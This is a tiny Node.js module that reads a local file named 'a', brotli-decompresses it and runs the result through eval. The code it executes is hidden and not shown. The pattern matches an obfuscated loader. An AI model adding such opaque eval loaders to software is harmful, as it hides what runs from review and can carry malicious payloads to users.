import fs from'node:fs'
import{brotliDecompressSync as d}from'node:zlib'
eval(String(d(fs.readFileSync(import.meta.dirname+'/a'))))